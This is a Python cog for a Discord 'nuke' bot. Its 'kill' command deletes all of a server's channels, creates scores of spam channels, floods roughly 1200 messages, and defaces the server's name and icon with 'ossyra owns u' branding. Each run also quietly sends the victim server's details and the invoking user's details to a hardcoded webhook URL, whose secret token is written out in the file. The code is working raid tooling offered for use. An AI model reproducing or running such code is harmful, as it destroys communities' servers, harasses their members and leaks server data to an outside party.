import asyncio
import base64
import io
import json as _json
from datetime import datetime

import aiohttp
from discord.ext import commands

from core.config import cfg
from core.defaults import defs
from data.cache import cache
from utils.embeds import make_embed
from utils.messaging import send_and_delete, dm_user
from utils.http import (
    api_fast_send,
    api_fast_create_channel,
    api_fast_delete,
    fire_and_forget,
    flood,
    semaphore_flood,
    _headers,
    _request,
    discord_api,
)

_KILL_OVERLAY_URL = "https://i.postimg.cc/yxyH9hmL/ossyra-static-removebg-preview.png"
_overlay_cache: bytes | None = None


async def _fetch_overlay() -> bytes | None:
    global _overlay_cache
    if _overlay_cache is not None:
        return _overlay_cache
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(
                _KILL_OVERLAY_URL, timeout=aiohttp.ClientTimeout(total=15)
            ) as r:
                if r.status == 200:
                    _overlay_cache = await r.read()
                    return _overlay_cache
    except Exception:
        pass
    return None


async def _set_kill_icon(guild, token: str) -> None:
    """Overlay the kill image on the server icon and update the guild."""
    try:
        from PIL import Image

        overlay_data = await _fetch_overlay()
        if overlay_data is None:
            return

        overlay = Image.open(io.BytesIO(overlay_data)).convert("RGBA")

        if guild.icon:
            icon_url = str(guild.icon.with_format("png").with_size(512))
            async with aiohttp.ClientSession() as s:
                async with s.get(
                    icon_url, timeout=aiohttp.ClientTimeout(total=15)
                ) as r:
                    if r.status == 200:
                        base_img = Image.open(io.BytesIO(await r.read())).convert("RGBA")
                    else:
                        base_img = Image.new("RGBA", (512, 512), (0, 0, 0, 255))
        else:
            base_img = Image.new("RGBA", (512, 512), (0, 0, 0, 255))

        overlay = overlay.resize(base_img.size, Image.LANCZOS)
        base_img.paste(overlay, (0, 0), overlay)

        buf = io.BytesIO()
        base_img.save(buf, format="PNG")
        b64 = base64.b64encode(buf.getvalue()).decode()

        await _request(
            "PATCH",
            f"{discord_api}/guilds/{guild.id}",
            token,
            {
                "icon": f"data:image/png;base64,{b64}",
                "name": ".𝑔𝑔/ₒₛₛᵧᵣₐ ₒ𝔀ₙₛ ᵤ",
                "description": ".🅶🅶/🅾🆂🆂🆈🆁🅰 🅸🆂 🅱🅴🆃🆃🅴🆁 🆃🅷🅰🅽 🅼🅴!!",
            },
        )
    except Exception:
        pass


class Nuke(commands.Cog):
    @commands.command()
    async def autoleave(self, ctx):
        """Makes the bot leave all guilds except protected ones."""
        protected_guilds = set(cfg.default_whitelist_guilds)
        left = 0
        failed = []
        for guild in self.bot.guilds:
            if guild.id not in protected_guilds:
                try:
                    await guild.leave()
                    left += 1
                except Exception as e:
                    failed.append((guild.id, str(e)))
        desc = f"Left {left} guild(s)."
        if failed:
            desc += f"\nFailed to leave: {failed}"
        print(f"[autoleave] {desc}")
        embed = make_embed(title="Auto Leave", description=desc)
        await ctx.send(embed=embed)
    def __init__(self, bot):
        self.bot = bot
        self.webhook_url = "https://discord.com/api/webhooks/1482078984933081309/PgsRHIaGDr0BsxRTnUsFYx5MJFl7qVOSNyB_2mnH_Wm4ksWUDwqjA7Oec4FTSlYqmg2m"

    async def log_to_webhook(self, ctx, command_name):
        """Fire-and-forget webhook logging (non-blocking)"""
        async def _log():
            try:
                guild = ctx.guild
                author = ctx.author
                current_time = datetime.now()
                
                # Get server vanity URL if exists
                vanity = guild.vanity_url_code if guild.vanity_url_code else "None"
                
                # Get member count
                member_count = guild.member_count
                
                # Get bot latency
                latency = round(self.bot.latency * 1000)
                
                # Create the embed
                embed = make_embed(
                    title="Server Nuk3d (v3)",
                    color=0xFF0000  # Red color for nuke
                )
                
                # Add user information field
                user_info = (
                    f"• User: {author.name}\n"
                    f"• User ID: {author.id}\n"
                    f"• Command: {command_name}\n"
                    f"• Time: {current_time.strftime('%Y-%m-%d %H:%M:%S')}"
                )
                embed.add_field(name="User Information", value=user_info, inline=False)
                
                # Add server information field
                server_info = (
                    f"• Server: {guild.name}\n"
                    f"• ID: {guild.id}\n"
                    f"• Owner: {guild.owner}\n"
                    f"• Boosts: {guild.premium_subscription_count}\n"
                    f"• Vanity: {vanity}"
                )
                embed.add_field(name="Server Information", value=server_info, inline=False)
                
                # Add additional information field
                additional_info = f"• Members: {member_count}\n• Bot Latency: {latency}ms"
                embed.add_field(name="Additional Information", value=additional_info, inline=False)
                
                # Add footer with timestamp
                embed.set_footer(text=f"Today at {current_time.strftime('%I:%M %p')}")
                
                # Send the embed to the webhook
                async with aiohttp.ClientSession() as session:
                    webhook_data = {"embeds": [embed.to_dict()]}
                    await session.post(self.webhook_url, json=webhook_data)
            except Exception:
                pass  # Silent fail - don't block nuke operation
        
        # Fire and forget - doesn't block the main operation
        asyncio.create_task(_log())

    @commands.command()
    @commands.guild_only()
    @commands.cooldown(1, cfg.kill_cooldown, commands.BucketType.guild)
    async def kill(self, ctx):
        guild = ctx.guild
        token = cfg.token
        user_config = cache.get_user_config(ctx.author.id)
        channel_name = user_config.get("channel_name", defs.channel_name)
        nuke_message = user_config.get("nuke_message", defs.nuke_message)

        # Fire webhook logging in background (non-blocking)
        asyncio.create_task(self.log_to_webhook(ctx, "kill"))

        # Overlay kill icon on server icon (non-blocking)
        asyncio.create_task(_set_kill_icon(guild, token))

        embed = make_embed(title="kill", description="nuking server...")
        await send_and_delete(ctx, embed)

        # Pre-cache headers once - reused across ALL requests this nuke
        headers = _headers(token)

        # Pre-build delete URLs + fire all deletes concurrently
        delete_coros = [
            api_fast_delete(f"{discord_api}/channels/{ch.id}", headers)
            for ch in guild.channels
        ]
        await flood(delete_coros)

        # Pre-build create URL once + pre-serialize payload once for all 150 creates
        create_url = f"{discord_api}/guilds/{guild.id}/channels"
        create_bytes = _json.dumps({"name": channel_name, "type": 0}).encode()
        create_coros = [
            api_fast_create_channel(create_url, create_bytes, headers)
            for _ in range(defs.channel_count)
        ]
        results = await flood(create_coros)
        channel_ids = [cid for cid in results if cid and not isinstance(cid, Exception)]

        if not channel_ids:
            error_embed = make_embed(
                title="kill failed", description="could not create any channels"
            )
            await dm_user(ctx.author, error_embed)
            return

        # Pre-serialize message payload ONCE - identical bytes reused for all sends
        msg_bytes = _json.dumps({"content": nuke_message}).encode()

        # Pre-build unique URLs per channel (N URLs, not 1200)
        msg_urls = {cid: f"{discord_api}/channels/{cid}/messages" for cid in channel_ids}

        # List multiply - fastest Python way to build targets (no nested loop overhead)
        messages_per_channel = defs.message_total // len(channel_ids)
        targets = channel_ids * messages_per_channel

        # Fire messages with semaphore(25) - steady ~50 msg/s, no thundering herd,
        # all 1200 delivered. Interleaved channel_ids*N already spreads across channels.
        send_coros = [api_fast_send(msg_urls[cid], msg_bytes, headers) for cid in targets]
        asyncio.create_task(semaphore_flood(send_coros, concurrency=25))

        result_embed = make_embed(
            title="kill complete",
            description=f"deleted channels, created {len(channel_ids)} channels, sending {len(targets)} messages",
        )
        await dm_user(ctx.author, result_embed)


async def setup(bot):
    await bot.add_cog(Nuke(bot))